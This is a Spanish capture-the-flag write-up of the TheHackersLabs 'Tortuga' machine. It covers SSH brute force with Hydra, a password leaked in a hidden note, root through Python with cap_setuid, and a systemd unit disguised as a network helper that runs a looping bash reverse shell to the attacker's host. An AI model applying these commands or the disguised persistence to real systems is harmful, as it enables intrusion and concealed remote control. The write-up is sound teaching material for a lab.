---
title: "TheHackersLabs: Tortuga"
cover: "/images/writeups/Tortuga/cover.png"
date: 2027-01-02
draft: false
plataforma: "The Hackers Labs"
tags: ["ctf", "thehackerslabs", "web-enumeration", "hydra", "ssh-brute-force", "capabilities", "cap-setuid", "gtfobins", "reverse-shell", "systemd-persistence"]
categories: ["writeups"]
summary: "Recorrido completo de la máquina Tortuga de TheHackersLabs: enumeración web manual como fuente de inteligencia de usuarios, fuerza bruta contra SSH con Hydra y rockyou, validación de credenciales con NetExec, movimiento lateral mediante contraseña expuesta en fichero oculto, escalada de privilegios abusando de la capability CAP_SETUID en Python y persistencia mediante unidad systemd con reverse shell."
sistema: ["linux"]
dificultad: "principiante"
---

*Un recorrido completo de la máquina TORTUGA, detallando cómo una pista conversacional en el HTML se convierte en la llave de la cadena completa: identificación del usuario grumete en el contenido web, fuerza bruta SSH que revela una contraseña trivial, movimiento lateral gracias a credenciales expuestas en un fichero oculto del directorio personal, escalada a root abusando de una capability Linux mal asignada al intérprete Python, y persistencia final con una unidad systemd que mantiene una reverse shell incluso tras reinicios.*

**Publicado el 2 de enero de 2027 · Por Ne0t3k · 10 minutos de lectura**

La máquina TORTUGA de TheHackersLabs plantea un escenario clásico de dos servicios: SSH y HTTP, ambos en versiones recientes de Debian. Sin vulnerabilidades notorias a la vista, todo el compromiso pivota sobre errores humanos y de configuración: una contraseña débil reutilizable, un secreto escrito en texto plano en un dotfile, y una capability peligrosa asignada a un intérprete generalista. La cadena ilustra cómo tres fallos de hardening "menores" se encadenan hasta root total, y cómo un atacante puede anclarse al sistema con persistencia a nivel de systemd.

IP objetivo: `10.0.2.17`. IP atacante: `10.0.2.3`. Las flags se muestran parcialmente censuradas para no facilitar la resolución directa a terceros; el objetivo de este artículo es documentar la metodología, no las respuestas.

## Enumeración

Un escaneo de descubrimiento de hosts localiza el objetivo en la red local:

<pre class="term-log">
<span class="cmd">$ nmap -sP 10.0.2.0/24</span>
Starting Nmap 7.99 ( [https://nmap.org](https://nmap.org) ) at 2027-01-02 11:47 +0100
Nmap scan report for 10.0.2.1
Host is up (0.00034s latency).
MAC Address: 52:54:00:12:35:00 (QEMU virtual NIC)
Nmap scan report for 10.0.2.2
Host is up (0.00017s latency).
MAC Address: 08:00:27:6B:95:5D (Oracle VirtualBox virtual NIC)
<span class="hl">Nmap scan report for 10.0.2.17
Host is up (0.00056s latency).
MAC Address: 08:00:27:16:FC:70 (Oracle VirtualBox virtual NIC)</span>
Nmap scan report for 10.0.2.3
Host is up.
Nmap done: 256 IP addresses (4 hosts up) scanned in 11.22 seconds
</pre>

**Desglose de parámetros:**

- `-sP`: escaneo de ping (skip port scan); envía ICMP echo, TCP SYN al 443 y TCP ACK al 80 para determinar hosts activos.

El escaneo dirigido con detección de servicio y modo agresivo confirma los puertos expuestos:

<pre class="term-log">
<span class="cmd">$ nmap -sSV -A -p- --open 10.0.2.17</span>
Starting Nmap 7.99 ( [https://nmap.org](https://nmap.org) ) at 2027-01-02 11:48 +0100
Nmap scan report for 10.0.2.17
Host is up (0.00067s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
<span class="hl">22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u7 (protocol 2.0)</span>
| ssh-hostkey: 
|   256 bd:bc:74:bc:a6:ab:09:29:2d:88:42:16:91:93:b1:a4 (ECDSA)
|_  256 3b:99:fe:7e:ab:ae:b3:a7:05:b2:d1:73:08:6e:e7:a9 (ED25519)
<span class="hl">80/tcp open  http    Apache httpd 2.4.62 ((Debian))</span>
|_http-title: Isla Tortuga
|_http-server-header: Apache/2.4.62 (Debian)
MAC Address: 08:00:27:16:FC:70 (Oracle VirtualBox virtual NIC)
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS details: Linux 4.15 - 5.19, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
TRACEROUTE
HOP RTT     ADDRESS
1   0.67 ms 10.0.2.17

Nmap done: 1 IP address (1 host up) scanned in 25.56 seconds
</pre>

**Desglose de parámetros:**

- `-sS`: escaneo SYN (semiabierto); confirma los puertos por respuesta syn-ack sin completar el handshake.
- `-sV`: detección de versión de servicio mediante fingerprinting.
- `-A`: modo agresivo; combina detección de SO, detección de versión, scripts NSE por defecto y traceroute.
- `-p-`: rango completo de puertos (1-65535).
- `--open`: muestra únicamente puertos en estado abierto.

Dos servicios solamente: OpenSSH 9.2p1 sobre Debian 12 (bookworm) y Apache 2.4.62 sirviendo "Isla Tortuga". Ambos en versiones recientes, sin CVEs prácticas conocidas — la vía de entrada tendrá que venir de errores de configuración o credenciales.

## Web — Pistas en el contenido

Se examina el sitio servido por Apache. La página principal enlaza a dos rutas PHP.

<pre class="term-log">
<span class="cmd">$ curl -s http://10.0.2.17/</span>
&lt;h1&gt;Bienvenido a Isla Tortuga&lt;/h1&gt;
&lt;h2&gt;El refugio de los corsarios&lt;/h2&gt;
&lt;p&gt;
    &lt;a href="<span class="hl">mapa.php</span>"&gt;Ver el mapa de la isla&lt;/a&gt; | 
    &lt;a href="<span class="hl">tripulacion.php</span>"&gt;Conocer la tripulación&lt;/a&gt;
&lt;/p&gt;
</pre>

![Página Web](/images/writeups/Tortuga/01-Web.png)

Revisión manual de ambas páginas:

<pre class="term-log">
<span class="cmd">$ curl -s http://10.0.2.17/mapa.php</span>
...
&lt;p&gt;"Ey &lt;b&gt;<span class="hl">grumete</span>&lt;/b&gt; revisa la nota oculta que dejado en tu camarote..."&lt;/p&gt;
</pre>

![Página Web](/images/writeups/Tortuga/02-WebMapa.png)

<pre class="term-log">
<span class="cmd">$ curl -s http://10.0.2.17/tripulacion.php</span>
&lt;ul&gt;
    &lt;li&gt;&lt;b&gt;<span class="hl">Capitán Barbanegra</span>&lt;/b&gt; – Estratega implacable.&lt;/li&gt;
    &lt;li&gt;&lt;b&gt;<span class="hl">Corsario Rojo</span>&lt;/b&gt; – Maestro de la espada.&lt;/li&gt;
    &lt;li&gt;&lt;b&gt;<span class="hl">Grumete Verde</span>&lt;/b&gt; – Aprendiz despistado.&lt;/li&gt;
    &lt;li&gt;&lt;b&gt;<span class="hl">Timón de Hierro</span>&lt;/b&gt; – El que nunca pierde el rumbo.&lt;/li&gt;
&lt;/ul&gt;
</pre>

![Página Web](/images/writeups/Tortuga/03-WebTripulacion.png)

El texto de `mapa.php` hace hincapié en un nombre propio: **grumete**, posible usuario del sistema. Además anticipa lo que encontraremos tras el acceso: una "nota oculta" en su "camarote", es decir, un dotfile en el directorio personal del usuario. El listado de `tripulacion.php` suministra además los apodos de los demás miembros (Capitán, Corsario, Timón), útiles como base de un diccionario de usuarios si fuese necesario.

## Acceso inicial — Fuerza bruta SSH con Hydra

Se lanza el ataque de diccionario contra el servicio SSH con el usuario identificado:

<pre class="term-log">
<span class="cmd">$ hydra -l grumete -P /usr/share/wordlists/rockyou.txt ssh://10.0.2.17 -t 4 -V</span>
Hydra v9.7 (c) 2023 by van Hauser/THC &amp; David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra ([https://github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra)) starting at 2027-01-02 12:34:37
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 1 task per 1 server, overall 1 task, 1 login try (l:1/p:1), ~1 try per task
[DATA] attacking ssh://10.0.2.17:22/
[ATTEMPT] target 10.0.2.17 - login "grumete" - pass "1234" - 1 of 1 [child 0] (0/0)
<span class="hl">[22][ssh] host: 10.0.2.17   login: grumete   password: ...</span>
1 of 1 target successfully completed, 1 valid password found
Hydra ([https://github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra)) finished at 2027-01-02 12:34:37
</pre>

**Desglose de parámetros:**

- `-l`: usuario específico a atacar.
- `-P`: wordlist de contraseñas (`rockyou.txt`).
- `-t 4`: número de tareas paralelas. OpenSSH limita las conexiones de autenticación simultáneas mediante `MaxStartups`; valores altos provocan descartes, falsos negativos y ruido en logs. Con 4 hilos el ataque es más lento pero fiable.
- `-V`: modo verbose; muestra cada intento en vivo.

Antes de abrir sesión interactiva se valida con NetExec:

<pre class="term-log">
<span class="cmd">$ nxc ssh 10.0.2.17 -u grumete -p ...</span>
SSH         10.0.2.17   22     10.0.2.17    [*] SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u7
SSH         10.0.2.17   22     10.0.2.17    <span class="hl-green">[+] grumete:1234  Linux - Shell access!</span>
</pre>

Con la credencial verificada, se establece el acceso:

<pre class="term-log">
<span class="cmd">$ ssh grumete@10.0.2.17</span>
grumete@10.0.2.17's password: 
Linux TheHackersLabs-Tortuga 6.1.0-38-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.147-1 (2025-08-02) x86_64
...
grumete@TheHackersLabs-Tortuga:~$ id && hostname
uid=1002(grumete) gid=1002(grumete) grupos=1002(grumete)
TheHackersLabs-Tortuga
</pre>

## Movimiento lateral — Nota oculta con credenciales

La enumeración del directorio personal confirma la pista del mapa: existe la "nota oculta en el camarote" como dotfile `.nota.txt`:

<pre class="term-log">
<span class="cmd">grumete@TheHackersLabs-Tortuga:~$ ls -la</span>
total 28
drwxr-xr-x 2 grumete grumete 4096 sep  5  2025 .
drwxr-xr-x 4 root    root    4096 sep  5  2025 ..
lrwxrwxrwx 1 grumete grumete    9 sep  5  2025 .bash_history -&gt; /dev/null
-rw-r--r-- 1 grumete grumete  220 abr 23  2023 .bash_logout
-rw-r--r-- 1 grumete grumete 3564 sep  5  2025 .bashrc
<span class="hl">-rw-r--r-- 1 root    root    791 sep  5  2025 .nota.txt</span>
-rw-r--r-- 1 grumete grumete  807 abr 23  2023 .profile
-r-------- 1 grumete grumete   33 sep  5  2025 user.txt

<span class="cmd">grumete@TheHackersLabs-Tortuga:~$ cat user.txt</span>
<span class="hl-green">26411a...</span>

<span class="cmd">grumete@TheHackersLabs-Tortuga:~$ cat .nota.txt</span>
Querido grumete,
...
La puerta de la cámara del timón está asegurada con la contraseña: 
    <span class="hl">"mar..."</span>
...
— El Capitán
</pre>

Detalle crítico desde la óptica defensiva: `.nota.txt` pertenece a `root:root` pero con permisos `644` — legible por cualquier usuario del sistema. El secreto quedó protegido por "ocultación" (el punto inicial) en lugar de por permisos, una confusión clásica entre obscuridad y control de acceso.

Se descarta la vía sudo para grumete y se enumeran los usuarios con shell del sistema:

<pre class="term-log">
<span class="cmd">grumete@TheHackersLabs-Tortuga:~$ sudo -l</span>
Sorry, user grumete may not run sudo on TheHackersLabs-Tortuga.

<span class="cmd">grumete@TheHackersLabs-Tortuga:~$ cat /etc/passwd | grep "bash"</span>
root:x:0:0:root:/root:/bin/bash
<span class="hl">capitan:x:1001:1001::/home/capitan:/bin/bash</span>
grumete:x:1002:1002::/home/grumete:/bin/bash
</pre>

La contraseña de la nota abre la cuenta de `capitan` mediante reutilización directa:

<pre class="term-log">
<span class="cmd">grumete@TheHackersLabs-Tortuga:~$ su capitan</span>
Contraseña: <span class="hl">mar...</span>
capitan@TheHackersLabs-Tortuga:/home/grumete$ id && hostname
<span class="hl">uid=1001(capitan) gid=1001(capitan) grupos=1001(capitan)</span>
TheHackersLabs-Tortuga
</pre>

## Escalada de privilegios — CAP_SETUID en Python

La enumeración de capabilities del sistema revela el vector:

<pre class="term-log">
<span class="cmd">capitan@TheHackersLabs-Tortuga:/home/grumete$ getcap -r / 2&gt;/dev/null</span>
/usr/bin/ping cap_net_raw=ep
<span class="hl">/usr/bin/python3.11 cap_setuid=ep</span>
</pre>

### Por qué esta configuración es una vulnerabilidad

Las capabilities fragmentan el poder tradicional de root en privilegios granulares. `cap_setuid` concede exactamente uno: la capacidad de invocar `setuid()` para adoptar cualquier UID del sistema, incluido el 0. La notación `=ep` indica que la capability es *effective* (activa desde el arranque del proceso) y *permitted* (utilizable).

Asignada a un intérprete generalista como Python, equivale funcionalmente a un SUID root: cualquier usuario que ejecute ese binario puede llamar `os.setuid(0)` dentro del intérprete y lanzar después una shell que herede el UID 0. Es un vector más silencioso que SUID porque muchas auditorías centradas en `find -perm -4000` no revisan capabilities. GTFOBins lo documenta como vector de escalada para el binario python.

Se ejecuta el one-liner de GTFOBins:

<pre class="term-log">
<span class="cmd">capitan@TheHackersLabs-Tortuga:/home/grumete$ /usr/bin/python3.11 -c 'import os; os.setuid(0); os.execl("/bin/bash", "bash")'</span>
root@TheHackersLabs-Tortuga:/home/grumete# id && hostname
<span class="hl">uid=0(root) gid=1001(capitan) grupos=1001(capitan)</span>
TheHackersLabs-Tortuga

<span class="cmd">root@TheHackersLabs-Tortuga:/root# cat root.txt</span>
<span class="hl-green">c3f63...</span>
</pre>

## Persistencia — Reverse shell con systemd

Para mantener el acceso root de forma permanente, incluido tras reinicios de la máquina, se crea una unidad systemd camuflada con un nombre de servicio auxiliar de red:

**Unidad `/etc/systemd/system/systemd-networkd-helper.service`:**

```ini
[Unit]
Description=Network configuration helper
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash -c 'while true; do bash -i >& /dev/tcp/10.0.2.3/443 0>&1; sleep 60; done'
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
```

**Diseño de la persistencia:**

- El bucle `while true` con `sleep 60` reintenta la conexión cada minuto si el listener no está activo.
- `Restart=always` + `RestartSec=30` añade una segunda red de seguridad: systemd relanza el proceso si muere.
- `WantedBy=multi-user.target` garantiza el arranque automático tras reboot.
- El puerto 443 se elige por su baja probabilidad de filtrado saliente.

**Activación:**

<pre class="term-log">
<span class="cmd">root@TheHackersLabs-Tortuga:/root# chmod 644 /etc/systemd/system/systemd-networkd-helper.service</span>
<span class="cmd">root@TheHackersLabs-Tortuga:/root# systemctl daemon-reload</span>
<span class="cmd">root@TheHackersLabs-Tortuga:/root# systemctl enable --now systemd-networkd-helper.service</span>
Created symlink /etc/systemd/system/multi-user.target.wants/systemd-networkd-helper.service → /etc/systemd/system/systemd-networkd-helper.service.
</pre>

**Recepción en Kali:**

<pre class="term-log">
<span class="cmd">$ nc -nlvp 443</span>
listening on [any] 443 ...
connect to [10.0.2.3] from (UNKNOWN) [10.0.2.17] 38956
bash: no se puede establecer el grupo de proceso de terminal (2271): Función ioctl no apropiada para el dispositivo
bash: no hay control de trabajos en este shell
root@TheHackersLabs-Tortuga:/# id && hostname
<span class="hl">uid=0(root) gid=0(root) grupos=0(root)</span>
TheHackersLabs-Tortuga
</pre>

![Página Web](/images/writeups/Tortuga/04-Persistencia.png)

## Conclusión

La cadena de compromiso de Tortuga demuestra que no hacen falta CVEs para el control total de un sistema: tres errores de hardening humanos se encadenaron hasta root. Una contraseña trivial en MIT (1234) saltó por fuerza bruta en el primer intento; un secreto valioso se confió a la "seguridad por ocultación" de un dotfile con permisos legibles por todos; y una capability sensata en teoría (`CAP_SETUID`) resultó catastrófica al asignarse a un intérprete generalista. La persistencia mediante systemd ilustra cómo el atacante ancla el acceso privilegiado por encima de reinicios y cierres de sesión.

**Medidas correctivas:** políticas de contraseñas robustas y bloque de contraseñas comunes vía PAM (`pam_pwquality`), auditar el filesystem de secretos en texto plano y aplicar `chmod 600` a ficheros sensibles, revisar periódicamente las capabilities asignadas (`getcap -r /`), y monitorizar la creación de unidades systemd no autorizadas y las conexiones salientes persistentes hacia puertos comunes sin TLS real.

## Certificado de máquina completada

![Certificado de finalización — Snake (The Hackers Labs)](/images/writeups/Tortuga/certificado-neotek-tortuga.png)
